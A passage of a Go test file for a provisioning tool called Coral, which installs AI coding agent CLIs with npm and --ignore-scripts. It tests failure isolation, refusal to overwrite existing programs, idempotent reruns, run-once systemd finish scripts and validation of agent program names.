		require.NoError(t, os.WriteFile(filepath.Join(bin, name), []byte("#!/bin/sh\n"+body+"\n"), 0o755))
	}
	stub("apt-get", "exit 0")
	stub("install", "exit 0")
	stub("runuser", `shift 3; exec "$@"`) // runuser -u coral -- CMD...
	stub("npm", `while [ $# -gt 0 ]; do case "$1" in --prefix) p="$2";; esac; last="$1"; shift; done
case "$last" in *claude-code*) b=claude;; *codex*) b=codex;; *pi-coding*|*pi@*) b=pi;; *) b=other;; esac
eval "code=\${EXIT_$(echo $b | tr a-z A-Z):-0}"
mkdir -p "$p/bin" "$p/lib/node_modules/$(echo "$last" | sed 's/@[0-9.]*$//')"
echo "$b" >> "$p/npm.log"
printf '#!/bin/sh\nexit %s\n' "$code" > "$p/bin/$b"; chmod 755 "$p/bin/$b"`)
	stub("ln", `[ "$1" = -s ] && [ "$2" = -T ] || exit 2
[ -e "$4" ] || [ -L "$4" ] && exit 1
exec /bin/ln -s "$3" "$4"`)
	script := strings.ReplaceAll(strings.ReplaceAll(agentsScript(agents), "/opt/coral-agents", prefix), "/usr/local/bin", localbin)
	path := filepath.Join(dir, "agents.sh")
	require.NoError(t, os.WriteFile(path, []byte(script), 0o755))
	cmd := exec.Command(sh, path)
	env := []string{"PATH=" + bin + ":/usr/bin:/bin", "HOME=" + dir}
	for b, c := range exits {
		env = append(env, "EXIT_"+strings.ToUpper(b)+"="+c)
	}
	cmd.Env = env
	var stderr strings.Builder
	cmd.Stderr = &stderr
	code := 0
	if err := cmd.Run(); err != nil {
		ee, ok := err.(*exec.ExitError)
		require.True(t, ok, err)
		code = ee.ExitCode()
	}
	return agentsResult{code: code, stderr: stderr.String(), prefix: prefix, localbin: localbin}
}

func exists(p string) bool { _, err := os.Lstat(p); return err == nil }

// A CLI whose --version fails after an install with --ignore-scripts fails THAT agent only (Security's ruling, #9934): it is REMOVED (no link, no files), the other agent still installs, the script says so loudly,
// names each failed agent and ends NON-zero; the message does not suggest enabling scripts.
func TestAgentsScriptFailsOnlyTheAgentWhoseCLIDoesNotStart(t *testing.T) {
	r := agentsRun(t, []string{"claude@2.0.0", "codex@0.1.0"}, map[string]string{"claude": "1", "codex": "0"}, nil)
	assert.NotZero(t, r.code, "a failed agent ends the run non-zero")
	assert.Contains(t, r.stderr, "claude did not start after an install with --ignore-scripts")
	assert.Contains(t, r.stderr, "FAILED agents: claude")
	assert.NotContains(t, r.stderr, "FAILED agents: claude codex")
	assert.NotContains(t, strings.ToLower(r.stderr), "enable scripts")
	assert.Contains(t, r.stderr, "is NOT run and is not to be enabled by hand")
	assert.False(t, exists(filepath.Join(r.localbin, "claude")), "no link left for the failed agent")
	assert.False(t, exists(filepath.Join(r.prefix, "bin", "claude")), "and no file")
	assert.False(t, exists(filepath.Join(r.prefix, "lib", "node_modules", "@anthropic-ai", "claude-code")), "and no package folder")
	assert.True(t, exists(filepath.Join(r.localbin, "codex")), "the other agent still installed and is linked")
	assert.True(t, exists(filepath.Join(r.prefix, "bin", "codex")))
}

func TestAgentsScriptWithEveryCLIWorkingEndsZero(t *testing.T) {
	r := agentsRun(t, []string{"claude@2.0.0", "codex@0.1.0"}, nil, nil)
	assert.Zero(t, r.code, r.stderr)
	assert.True(t, exists(filepath.Join(r.localbin, "claude")))
	assert.True(t, exists(filepath.Join(r.localbin, "codex")))
}

// The link is made without -f: a program already at that name is never replaced (its hash is unchanged), that agent fails and is removed, and the rest go on.
func TestAgentsScriptNeverReplacesAnExistingProgram(t *testing.T) {
	existing := "#!/bin/sh\necho the real claude\n"
	before := sha256.Sum256([]byte(existing))
	r := agentsRun(t, []string{"claude@2.0.0", "codex@0.1.0"}, nil, map[string]string{"claude": existing})
	got, err := os.ReadFile(filepath.Join(r.localbin, "claude"))
	require.NoError(t, err)
	assert.Equal(t, before, sha256.Sum256(got), "the existing program is untouched")
	assert.NotZero(t, r.code)
	assert.Contains(t, r.stderr, "already exists in "+r.localbin)
	assert.Contains(t, r.stderr, "FAILED agents: claude")
	assert.False(t, exists(filepath.Join(r.prefix, "bin", "claude")), "the agent's own copy is removed")
	assert.True(t, exists(filepath.Join(r.localbin, "codex")))
}

// An agent's program name is plain, is not one of Coral's nine programs and not one the machine uses: each of the nine refused, a slash, dot-dot, leading dash, space, control character and a long name refused.
func TestValidateAgentBinary(t *testing.T) {
	for _, name := range releasePrograms {
		assert.Error(t, validateAgentBinary(name), "%s is one of Coral's programs", name)
	}
	for _, name := range reservedAgentNames {
		assert.Error(t, validateAgentBinary(name), "%s is reserved", name)
	}
	for _, name := range []string{"", "a/b", "/usr/bin/x", "..", "../x", "-x", "--help", "a b", " claude", "claude ", "cl\naude", "cl\x00aude", "Claude", "1claude", "claude.exe", strings.Repeat("a", 33)} {
		assert.Error(t, validateAgentBinary(name), "%q", name)
	}
	for _, name := range []string{"claude", "codex", "pi", "agy", "a", strings.Repeat("a", 32)} {
		assert.NoError(t, validateAgentBinary(name), name)
	}
	// and the agents Coral installs by name pass the rule
	for _, entry := range []string{"claude@2.0.0", "codex@0.1.0", "pi@0.5.1", "agy@sha256:" + strings.Repeat("ab", 32)} {
		_, err := resolveAgents([]string{entry})
		assert.NoError(t, err, entry)
	}
}

// The finish unit cannot loop (coral-go Security's SHOULD on 6c): coral-finish.path fires on PathExists of the done file, so the finish script removes that file FIRST, before anything slow; and the agents run once per boot,
// guarded by a marker written before they start, so a failed agent is not retried by a second start.
func TestFinishScriptRemovesTheDoneFileFirstAndRunsAgentsOnce(t *testing.T) {
	commands := func(script string) []string {
		var cmds []string
		for _, l := range strings.Split(script, "\n") {
			if l != "" && !strings.HasPrefix(l, "#") {
				cmds = append(cmds, l)
			}
		}
		return cmds
	}
	script := finishScript(true)
	require.NotEmpty(t, commands(script))
	assert.Equal(t, "rm -f /run/coral/bootstrap.d/done", commands(script)[0], "the done file goes before any other command")
	assert.Equal(t, "rm -f /run/coral/bootstrap.d/done", commands(finishScript(false))[0])
	assert.Contains(t, finishPathUnit(), "PathExists=/run/coral/bootstrap.d/done", "this is the file the path unit watches")
	assert.Less(t, strings.Index(script, "rm -f /run/coral/bootstrap.d/done"), strings.Index(script, "/usr/local/sbin/coral-machine-agents"), "and before the slow agent install")
	assert.Less(t, strings.Index(script, "touch /var/lib/coral-machine/agents-done"), strings.Index(script, "/usr/local/sbin/coral-machine-agents"), "the marker is written before the agents start")
	assert.Contains(t, script, "[ ! -e /var/lib/coral-machine/agents-done ]", "and a second start does not run them again")
	assert.NotContains(t, finishScript(false), "agents-done", "no agents, no marker")
}

// A second run of the generated agents script (the timer after a reboot, a retrigger) is idempotent: an agent that is installed, runs and is linked is counted installed and skipped: npm is not called again, nothing is
// removed, the link and the files stay and the run ends zero (coral-go Security's SHOULD on 6e).
func TestAgentsScriptSecondRunRemovesNothing(t *testing.T) {
	dir := t.TempDir()
	entries := []string{"claude@2.0.0", "codex@0.1.0"}
	first := agentsRunIn(t, dir, entries, nil, nil)
	require.Zero(t, first.code, first.stderr)
	logBefore, err := os.ReadFile(filepath.Join(first.prefix, "npm.log"))
	require.NoError(t, err)
	target, err := os.Readlink(filepath.Join(first.localbin, "claude"))
	require.NoError(t, err)
	second := agentsRunIn(t, dir, entries, nil, nil)
	assert.Zero(t, second.code, second.stderr)
	assert.NotContains(t, second.stderr, "FAILED")
	logAfter, err := os.ReadFile(filepath.Join(second.prefix, "npm.log"))
	require.NoError(t, err)
	assert.Equal(t, string(logBefore), string(logAfter), "npm was not called a second time")
	for _, b := range []string{"claude", "codex"} {
		assert.True(t, exists(filepath.Join(second.localbin, b)), "%s is still linked", b)
		assert.True(t, exists(filepath.Join(second.prefix, "bin", b)), "%s is still installed", b)
	}
	again, err := os.Readlink(filepath.Join(second.localbin, "claude"))
	require.NoError(t, err)
	assert.Equal(t, target, again, "the link is unchanged")
}

// The finish script switches the path and the timer off for good as its last act and keeps its once-only marker on disk (/run is tmpfs: gone after a reboot, while the timer fires after every boot).
func TestFinishScriptSwitchesItsTriggersOffAndKeepsTheMarkerOnDisk(t *testing.T) {
	script := finishScript(true)
	assert.Contains(t, script, "install -d -m 0700 /var/lib/coral-machine")
	assert.Contains(t, script, "touch /var/lib/coral-machine/agents-done")
	assert.NotContains(t, script, "/run/coral/agents-started", "the marker is not on tmpfs")
	disable := "systemctl disable --now coral-finish.timer coral-finish.path"
	assert.Contains(t, script, disable)
	assert.Contains(t, finishScript(false), disable, "with or without agents")
	assert.Greater(t, strings.Index(script, disable), strings.Index(script, "/usr/local/sbin/coral-machine-agents"), "after the agents")
	assert.Less(t, strings.Index(script, disable), strings.Index(script, "exit $rc"), "before the exit")
}
